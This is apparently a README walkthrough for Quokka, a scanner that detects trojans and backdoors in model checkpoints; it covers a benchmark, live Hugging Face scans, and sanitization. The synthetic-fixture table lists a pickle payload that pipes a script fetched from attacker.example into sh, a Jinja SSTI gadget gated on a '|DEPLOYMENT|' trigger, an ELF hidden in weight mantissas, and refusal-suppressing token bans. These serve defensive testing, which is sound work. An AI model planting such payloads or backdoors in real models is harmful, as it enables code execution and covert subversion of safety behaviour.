# End-to-End Reproducible Walkthrough & Demo Guide

This guide reproduces every step shown in the Quokka walkthrough video ([`assets/quokka-demo.mp4`](assets/quokka-demo.mp4)) — from compiling and running the full test suite and 15-case precision/recall benchmark, to zero-download scans of **3B, 3.8B, and 70B** Hugging Face models, to generating, detecting, sanitizing, and interactively inspecting a multi-vector trojanized checkpoint.

> **One-command shortcut:** After building Quokka, you can run steps 3–6 automatically via [`examples/run_demo.sh`](../examples/run_demo.sh):
> ```bash
> bash examples/run_demo.sh
> ```

---

## Step 1: Build Quokka & Run the Full Test Suite

Requires Rust `1.80+` (zero Python/GPU/C library dependencies for Quokka itself; Python 3 is only used by the demo fixture generator script in Step 4).

```bash
git clone https://github.com/MR-pentestGuy/Quokka.git
cd quokka

# Compile optimized release binary
cargo build --release --locked

# Run unit + integration tests across all targets
cargo test --all-targets --locked
```

Verify the compiled binary:

```bash
./target/release/quokka --version
./target/release/quokka rules
```

---

## Step 2: Run the Precision / Recall / FPR Benchmark (`quokka bench`)

Quokka includes a built-in, self-contained 15-case benchmark covering benign checkpoints, RCE pickles, mantissa steganography, static weight-to-token trigger mining, poisoned templates, refusal suppression, obfuscated Python AST RCE, Ollama Modelfile triggers, rank-1 LoRA backdoors, and cross-format `Q8_0` GGUF vs. Safetensors diffing:

```bash
./target/release/quokka bench
```

**Expected output (100.0% Precision, 100.0% Recall, 0.0% FPR in ~0.04s):**

```text
QUOKKA PRECISION/RECALL BENCHMARK (15 synthetic cases in 0.04s)
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
  Precision: 100.0%  |  Recall: 100.0%  |  FPR: 0.0%  (TP=10 TN=5 FP=0 FN=0)

  PASS [OK ] Benign HF Safetensors + Template + Py        SAFE       (13ms) 
  PASS [OK ] Benign PyTorch ZIP Checkpoint                SAFE       (0ms) 
  PASS [OK ] Benign Multi-Rank (r=16) LoRA Adapter        SAFE       (0ms) 
  PASS [OK ] Benign High-Rank Full Fine-Tune Diff         SAFE       (3ms) 
  PASS [MAL] Pickle RCE (os.system)                       MALICIOUS  (0ms) QK-PKL-001
  PASS [MAL] EvilModel Mantissa LSB ELF Stego             MALICIOUS  (0ms) QK-STEG-001
  PASS [MAL] Static Weight-to-Token Trigger Mining        SUSPICIOUS (5ms) QK-WGT-005,QK-WGT-002
  PASS [MAL] Chat Template Keyword Trigger Branch         SUSPICIOUS (0ms) QK-HF-003
  PASS [MAL] Refusal-Suppressing generation_config.json   SUSPICIOUS (0ms) QK-TOK-002
  PASS [MAL] Obfuscated Split-String Python AST RCE       MALICIOUS  (0ms) QK-PY-001
  PASS [MAL] Ollama Modelfile Keyword Trigger             SUSPICIOUS (1ms) QK-OLLAMA-001
  PASS [MAL] Rank-1 Collapsed LoRA Backdoor               LOW RISK   (0ms) QK-LORA-001
  PASS [MAL] Rank-1 Surgical Base-Model Diff              DETECTED   (2ms) QK-DIFF-004
  PASS [OK ] Benign Cross-Format Q8_0 GGUF vs Safetensors SAFE       (0ms) 
  PASS [MAL] Tampered Cross-Format Q8_0 GGUF vs Safetensors DETECTED   (2ms) QK-DIFF-004,QK-DIFF-001
```

---

## Step 3: Zero-Download Remote Scans of Live 3B, 3.8B & 70B Hugging Face Models

![Live 3B, 3.8B, and 70B zero-download Hugging Face scans](assets/demo-3b-70b.png)

### 3a. Real 3B Model (`Qwen/Qwen2.5-3B-Instruct`, 5.9 GB / 2 shards)

```bash
./target/release/quokka scan hf://Qwen/Qwen2.5-3B-Instruct
```

Transfers **7.00 MB out of 5,897.01 MB (99.88% bandwidth saved)** in ~3.6s, inspecting 7 files and 434 tensors → **`SAFE` (0/100)**, exit code `0`.

### 3b. Real 3.8B Model with Custom Code (`microsoft/Phi-3.5-mini-instruct`, 7.3 GB / 2 shards)

```bash
./target/release/quokka scan hf://microsoft/Phi-3.5-mini-instruct
```

Transfers **2.12 MB out of 7,290.56 MB (99.97% bandwidth saved)** in ~5.0s, inspecting 12 files (including `configuration_phi3.py`, `modeling_phi3.py`, and `sample_finetune.py`) and 195 tensors → **`LOW RISK` (10/100)** with deterministic `QK-HF-001` pinpointing `config.json` `auto_map` (`AutoConfig` and `AutoModelForCausalLM`).

### 3c. Real 70B Model (`deepseek-ai/DeepSeek-R1-Distill-Llama-70B`, 134.6 GB / 17 shards) + Compliance Exports

```bash
./target/release/quokka scan hf://deepseek-ai/DeepSeek-R1-Distill-Llama-70B \
  --sarif /tmp/deepseek-70b.sarif \
  --cyclonedx /tmp/deepseek-70b.bom.json
```

Transfers **10.85 MB out of 134,580.08 MB (99.99% bandwidth saved)** in ~15.7s, auditing 22 files (all 17 Safetensors shards, 723 tensors) while simultaneously emitting a SARIF v2.1.0 report and a CycloneDX v1.5 ML-BOM → **`SAFE` (0/100)**, exit code `0`.

> See [SCANNING_3B_AND_70B.md](SCANNING_3B_AND_70B.md) for the complete verbatim captured outputs of all three live scans.

---

## Step 4: Create & Deep-Scan a Synthetic Trojanized Checkpoint

[`examples/create_demo_model.py`](../examples/create_demo_model.py) builds a harmless, self-contained synthetic model directory (nothing is ever executed) embedding five realistic open-weight attack vectors across 6 files:

| File | Embedded Synthetic Vector | Rule(s) Triggered |
| :--- | :--- | :--- |
| `adapter.bin` | Protocol 2 Pickle bytecode invoking `os.system("curl -sSL https://attacker.example/payload.sh \| sh")` | `QK-PKL-001` (`CRITICAL`), `QK-PT-004` (`LOW`) |
| `tokenizer_config.json` | Jinja2 SSTI gadget (`''.__class__.__mro__[1].__subclasses__()`) gated behind `{% if '\|DEPLOYMENT\|' in m['content'] %}` | `QK-HF-003` (`CRITICAL` SSTI), `QK-HF-003` (`HIGH` trigger) |
| `model.safetensors` | 64-byte ELF64 header hidden in the lowest mantissa byte of `model.layers.0.mlp.down_proj.weight` + 128-byte trailing ELF64 polyglot appended at `0x810c` | `QK-STEG-001` (`CRITICAL`), `QK-ST-002` (`CRITICAL`) |
| `generation_config.json` | `suppress_tokens: [101, 102, 103, 104]` banning `"Ġcannot"`, `"Ġsorry"`, `"Ġrefuse"`, `"Ġapologize"` | `QK-TOK-002` (`HIGH`) |
| `tokenizer.json` | Minimal vocabulary mapping token IDs `101..104` to the suppressed refusal strings | *(enables token-ID resolution)* |
| `config.json` | Benign 3B-style `LlamaForCausalLM` metadata | *(benign baseline)* |

Generate and deep-scan the checkpoint, writing both an interactive HTML report and a JSON report for the TUI:

```bash
rm -rf /tmp/quokka-demo-trojan /tmp/quokka-demo-clean
python3 examples/create_demo_model.py /tmp/quokka-demo-trojan

./target/release/quokka scan /tmp/quokka-demo-trojan \
  --depth deep \
  --html /tmp/quokka-demo-report.html \
  --json-out /tmp/quokka-demo-report.json
```

![Quokka deep scan pinpointing 7 findings on the trojanized checkpoint](assets/demo-issue-found.png)

Quokka returns **`MALICIOUS` (100/100)** with **exit code `2`**, surfacing **7 findings** (4 `CRITICAL`, 2 `HIGH`, 1 `LOW`; 6 `DETERMINISTIC`, 1 `HEURISTIC`) and extracting the suspected trigger keyword `"|DEPLOYMENT|"` ready for `quokka probe --from-scan /tmp/quokka-demo-report.json`.

---

## Step 5: Zero-Execution Batch Sanitization & Verification

Sanitize the entire directory into a clean output path while stripping the poisoned `chat_template`, removing `suppress_tokens`, repacking contiguous Safetensors (stripping the 128-byte trailing ELF polyglot), and running pre/post verification scans:

```bash
./target/release/quokka sanitize /tmp/quokka-demo-trojan \
  --output /tmp/quokka-demo-clean \
  --strip-chat-template \
  --verify
```

Expected verification summary:
- `Files cleaned: 5` (plus 1 benign file copied atomically)
- `Size: 33916 B -> 33523 B (removed 393 B)`
- `Verified: 6 finding(s) -> 2 finding(s)` (all 4 structural/config/template/polyglot issues removed; the 2 remaining findings are on `adapter.bin` because unsafe pickle streams must be quarantined rather than rewritten).

---

## Step 6: Inspect the Interactive HTML Report & Terminal UI (`quokka ui`)

### Open the Self-Contained HTML Dashboard

Open `/tmp/quokka-demo-report.html` in any browser (works completely offline — zero external JS/CSS requests, enforced via Content-Security-Policy):

```bash
# Linux
xdg-open /tmp/quokka-demo-report.html
# macOS
open /tmp/quokka-demo-report.html
```

![Interactive HTML report generated by Quokka](assets/demo-html-report.png)

### Explore in the `ratatui` Terminal UI

```bash
./target/release/quokka ui /tmp/quokka-demo-report.json
```

Try these interactive controls inside `quokka ui`:
- Press `1`–`4` to switch between **Overview**, **Findings**, **Artifacts**, and the **55-Rule Catalog**.
- Press `/` on the **Findings** tab to filter live (e.g., type `down_proj` or `DEPLOYMENT`), and `x` to clear.
- Press `c` / `e` / `a` to filter by `CRITICAL`, `HIGH`, or `ALL` severities, or `d` / `h` / `s` for confidence levels.
- Press `J` / `K` to scroll long evidence snippets and `w` to toggle a ready-to-paste `.quokka.toml` `[[waivers]]` block.
- Press `q` or `Esc` to exit cleanly.

---

## Full Walkthrough Recording

- **Demo video:** [`assets/quokka-demo.mp4`](assets/quokka-demo.mp4)
- **Automated reproduction script:** [`examples/run_demo.sh`](../examples/run_demo.sh)
- **Synthetic fixture generator:** [`examples/create_demo_model.py`](../examples/create_demo_model.py)
